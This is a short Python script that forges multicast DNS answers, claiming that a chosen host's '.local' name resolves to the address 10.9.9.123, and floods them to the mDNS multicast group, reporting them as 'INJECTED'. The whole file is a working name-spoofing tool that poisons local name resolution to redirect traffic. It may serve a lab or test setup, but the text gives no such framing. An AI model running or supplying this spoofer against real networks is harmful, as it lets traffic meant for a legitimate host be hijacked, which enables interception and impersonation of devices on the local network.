import socket, struct, sys, time
# Forge an mDNS A-record response for <host>.local and send to 224.0.0.251:5353.
host = sys.argv[1]          # e.g. "lasirena"
ifaddr = sys.argv[2]        # source addr, in iface subnet, e.g. 10.9.9.1
count = int(sys.argv[3]) if len(sys.argv) > 3 else 20
def name(n):
    out = b""
    for lab in n.split("."):
        out += bytes([len(lab)]) + lab.encode()
    return out + b"\x00"
hdr = struct.pack(">HHHHHH", 0, 0x8400, 0, 1, 0, 0)
anm = name(host + ".local")
ans = anm + struct.pack(">HHIH", 1, 0x8001, 120, 4) + socket.inet_aton("10.9.9.123")
pkt = hdr + ans
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_IF, socket.inet_aton(ifaddr))
s.setsockopt(socket.IPPROTO_IP, socket.IP_MULTICAST_TTL, 1)
s.bind((ifaddr, 0))
for i in range(count):
    s.sendto(pkt, ("224.0.0.251", 5353))
    time.sleep(0.05)
print("INJECTED", count, "A-responses for", host + ".local", flush=True)
